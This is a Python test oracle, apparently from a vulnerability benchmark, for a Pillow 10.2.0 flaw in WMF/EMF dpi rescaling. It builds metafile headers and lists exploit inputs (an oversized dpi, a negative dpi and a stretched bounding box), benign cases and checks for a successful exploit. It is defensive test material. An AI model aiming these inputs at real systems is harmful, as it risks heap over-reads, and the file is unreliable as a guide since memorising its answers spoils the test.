"""GHSA-9v9v-9qvf-h2hj: unchecked WMF/EMF dimensions reaching the native drawwmf handler.

In Pillow 10.2.0, WmfStubImageFile.load(dpi=...) rescales the image size from the
bounding box without a decompression-bomb check or a sign check, then passes the
size to the installed handler (on Windows the native drawwmf, which over-reads the
heap when given oversized dimensions). The fix rejects negative dpi and runs
Image._decompression_bomb_check on the rescaled size before the handler is reached.

drawwmf is compiled only on Windows, so the oracle installs a harmless recording
handler through the public WmfImagePlugin.register_handler API. That handler is the
sink: it records the size it was asked to render and returns a 1x1 image without
allocating anything. A call is exploited if that handler received a negative
dimension or a pixel count above the hard decompression-bomb limit.
"""

import io
import struct
import warnings

PAYLOAD_DESCRIPTION = (
    'an object {"kind": "wmf"|"emf", "bbox": [x0, y0, x1, y1], "inch": int (wmf units '
    'per inch, default 1440), "frame": [f0, f1, f2, f3] (emf frame, 0.01 mm), '
    '"dpi": int|null}. The oracle builds a placeable WMF or an EMF header from it, opens it '
    'with PIL.Image.open(formats=["WMF"]), and calls WmfStubImageFile.load(im, dpi=dpi) '
    "(or load(im) when dpi is null). A bare number is taken as the dpi for a "
    "default 1000x1000-unit WMF at 1440 units per inch."
)

EXPLOITS = [
    {"kind": "wmf", "bbox": [0, 0, 1000, 1000], "inch": 1440, "dpi": 1000000},
    {"kind": "wmf", "bbox": [0, 0, 1000, 1000], "inch": 1440, "dpi": -72},
    {"kind": "wmf", "bbox": [0, 0, 30000, 10], "inch": 72, "dpi": 28800},
]

BENIGN = [
    {"kind": "wmf", "bbox": [0, 0, 1440, 720], "inch": 1440, "dpi": None},
    {"kind": "wmf", "bbox": [0, 0, 1440, 720], "inch": 1440, "dpi": 144},
    {"kind": "wmf", "bbox": [0, 0, 2540, 2540], "inch": 2540, "dpi": 300},
    {"kind": "wmf", "bbox": [-500, -500, 500, 500], "inch": 1000, "dpi": 96},
    {"kind": "wmf", "bbox": [0, 0, 2880, 2880], "inch": 1440, "dpi": 600},
    {"kind": "wmf", "bbox": [100, 200, 1540, 920], "inch": 1440, "dpi": 72},
    {"kind": "wmf", "bbox": [0, 0, 30000, 10], "inch": 72, "dpi": 72},
    {"kind": "emf", "bbox": [0, 0, 640, 480], "frame": [0, 0, 16933, 12700], "dpi": None},
    {"kind": "emf", "bbox": [0, 0, 70000, 1], "frame": [0, 0, 100, 100], "dpi": None},
    {"kind": "emf", "bbox": [100, 100, 900, 700], "frame": [0, 0, 21167, 15875], "dpi": None},
    {"kind": "wmf", "bbox": [0, 0, 96, 96], "inch": 96, "dpi": None},
]

_MAX_PIXELS = 89478485  # Pillow's default Image.MAX_IMAGE_PIXELS
_HARD_LIMIT = 2 * _MAX_PIXELS


def _int(v, default):
    if isinstance(v, bool):
        return int(v)
    if isinstance(v, int):
        return v
    if isinstance(v, float) and v == v and abs(v) < 1e18:
        return int(v)
    return default


def _norm(payload):
    if isinstance(payload, (int, float)) and not isinstance(payload, bool):
        payload = {"kind": "wmf", "bbox": [0, 0, 1000, 1000], "inch": 1440, "dpi": payload}
    if not isinstance(payload, dict):
        payload = {}
    kind = payload.get("kind", "wmf")
    kind = "emf" if kind == "emf" else "wmf"
    bbox = payload.get("bbox")
    if not isinstance(bbox, list) or len(bbox) != 4:
        bbox = [0, 0, 1000, 1000]
    bbox = [_int(v, 0) for v in bbox]
    frame = payload.get("frame")
    if not isinstance(frame, list) or len(frame) != 4:
        frame = [0, 0, 100, 100]
    frame = [_int(v, 0) for v in frame]
    inch = _int(payload.get("inch", 1440), 1440)
    dpi = payload.get("dpi")
    if isinstance(dpi, bool) or not isinstance(dpi, (int, float)):
        dpi = None
    elif isinstance(dpi, float) and not (dpi == dpi and abs(dpi) < 1e15):
        dpi = None
    return kind, bbox, frame, inch, dpi


def _clamp(v, lo, hi):
    return max(lo, min(hi, v))


def _build(kind, bbox, frame, inch):
    if kind == "wmf":
        x0, y0, x1, y1 = [_clamp(v, -32768, 32767) for v in bbox]
        inch = _clamp(inch, 0, 65535)
        hdr = b"\xd7\xcd\xc6\x9a\x00\x00"
        hdr += struct.pack("<hhhh", x0, y0, x1, y1)
        hdr += struct.pack("<H", inch)
        hdr += b"\x00\x00\x00\x00"  # reserved
        hdr += b"\x00\x00"  # checksum (not verified)
        std = b"\x01\x00\t\x00" + b"\x00\x03" + bytes(12)
        data = hdr + std
        return data + bytes(max(0, 96 - len(data)))
    lo, hi = -(2 ** 31), 2 ** 31 - 1
    b = [_clamp(v, lo, hi) for v in bbox]
    f = [_clamp(v, lo, hi) for v in frame]
    emf = b"\x01\x00\x00\x00" + struct.pack("<i", 88)
    emf += struct.pack("<iiii", *b)
    emf += struct.pack("<iiii", *f)
    emf += b" EMF"
    emf += bytes(44)
    return emf


class _RecordingHandler:
    def __init__(self, rec):
        self.rec = rec

    def open(self, im):
        self.bbox = im.info.get("wmf_bbox")

    def load(self, im):
        from PIL import Image

        try:
            w, h = im.size
            self.rec["size"] = [int(w), int(h)]
        except Exception:
            self.rec["size"] = ["invalid"]
        return Image.new("RGB", (1, 1))


def setup(workdir):
    rec = {}
    ctx = {"rec": rec, "handler": _RecordingHandler(rec)}
    from PIL import WmfImagePlugin

    WmfImagePlugin.register_handler(ctx["handler"])
    return ctx


def invoke(func, ctx, payload):
    from PIL import Image, WmfImagePlugin

    rec = ctx["rec"]
    rec.clear()
    WmfImagePlugin.register_handler(ctx["handler"])
    kind, bbox, frame, inch, dpi = _norm(payload)
    data = _build(kind, bbox, frame, inch)
    out = {"opened": None, "loaded": None, "error": None}
    with warnings.catch_warnings():
        warnings.simplefilter("ignore")
        try:
            im = Image.open(io.BytesIO(data), formats=["WMF"])
        except Exception as e:
            out["error"] = "open:" + type(e).__name__
            return out
        try:
            out["opened"] = [int(v) for v in im.size]
        except Exception:
            out["opened"] = None
        try:
            if dpi is None:
                func(im)
            else:
                func(im, dpi=dpi)
        except Exception as e:
            out["error"] = type(e).__name__
    size = rec.get("size")
    out["loaded"] = list(size) if size is not None else None
    return out


def _bad_size(size):
    if not isinstance(size, list) or len(size) != 2:
        return size is not None
    w, h = size
    if not isinstance(w, int) or not isinstance(h, int):
        return True
    if w < 0 or h < 0:
        return True
    return w * h > _HARD_LIMIT


def exploited(ctx, payload, result):
    if not isinstance(result, dict):
        return False
    return _bad_size(result.get("loaded"))


def side_effect(ctx, payload):
    size = ctx["rec"].get("size")
    ctx["rec"].clear()
    return _bad_size(size)


def hostile(ctx, payload):
    kind, bbox, frame, inch, dpi = _norm(payload)
    if dpi is None:
        return False
    if dpi < 0:
        return True
    x0, y0, x1, y1 = bbox
    if kind == "wmf":
        if inch <= 0:
            return False
        w = (x1 - x0) * dpi / inch
        h = (y1 - y0) * dpi / inch
    else:
        return False
    return w < 0 or h < 0 or w * h > _HARD_LIMIT
